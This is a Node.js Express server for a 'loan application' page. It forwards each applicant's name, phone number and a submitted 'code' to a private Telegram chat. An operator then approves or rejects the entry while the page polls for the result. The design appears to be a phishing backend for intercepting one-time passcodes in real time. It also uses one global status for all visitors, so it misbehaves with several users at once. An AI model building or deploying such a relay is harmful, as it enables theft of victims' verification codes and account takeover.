const express = require('express');
const path = require('path');
const app = express();

const PORT = process.env.PORT || 3000;

// Middleware to parse JSON bodies
app.use(express.json());

// Serve static files from the current directory
app.use(express.static(__dirname));

// Serve the index.html on the root route
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// --- TELEGRAM BOT INTEGRATION ---

// IMPORTANT: Set these in your Render Dashboard under Environment Variables
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || 'YOUR_BOT_TOKEN_HERE';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || 'YOUR_CHAT_ID_HERE';

// Global variable to track the current application status
let currentStatus = 'pending'; 

// Endpoint for the frontend to submit the form data
app.post('/api/submit', async (req, res) => {
    const { firstName, lastName, phone, code } = req.body;

    // Reset status to pending for a new application
    currentStatus = 'pending';

    // Format the message for Telegram
    const message = `
🚨 *New Loan Application* 🚨

👤 *Name:* ${firstName} ${lastName}
📞 *Phone:* ${phone}
🔑 *Code:* ${code}

_Approve or Reject this application below._`;

    // Inline keyboard for Telegram
    const replyMarkup = {
        inline_keyboard: [
            [
                { text: "✅ APPROVE", callback_data: "approve" },
                { text: "❌ REJECT", callback_data: "reject" }
            ]
        ]
    };

    try {
        // Send message to Telegram
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });

        if (response.ok) {
            res.status(200).json({ success: true, message: "Sent to Telegram" });
        } else {
            const errorData = await response.json();
            console.error("Telegram API Error:", errorData);
            res.status(500).json({ success: false, message: "Telegram API failed" });
        }
    } catch (error) {
        console.error("Server Error:", error);
        res.status(500).json({ success: false, message: "Internal Server Error" });
    }
});

// Endpoint for the frontend to check if the admin has approved/rejected
app.get('/api/status', (req, res) => {
    res.json({ status: currentStatus });
});

// Webhook for Telegram to send button clicks back to our server
app.post('/api/telegram-webhook', (req, res) => {
    const { callback_query } = req.body;
    
    if (callback_query) {
        const action = callback_query.data; // 'approve' or 'reject'
        const messageId = callback_query.message.message_id;
        const chatId = callback_query.message.chat.id;
        
        // Update our status based on the button clicked
        currentStatus = action === 'approve' ? 'approved' : 'rejected';

        // Edit the Telegram message so the admin knows it's been processed
        let newText = action === 'approve' ? "✅ *Approved* - User notified." : "❌ *Rejected* - User notified.";
        
        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                text: newText,
                parse_mode: 'Markdown'
            })
        }).catch(err => console.error("Error updating Telegram message:", err));

        // Acknowledge the button click to Telegram (removes the loading state on the button)
        res.sendStatus(200);
    } else {
        res.sendStatus(200);
    }
});

// Start the server
app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});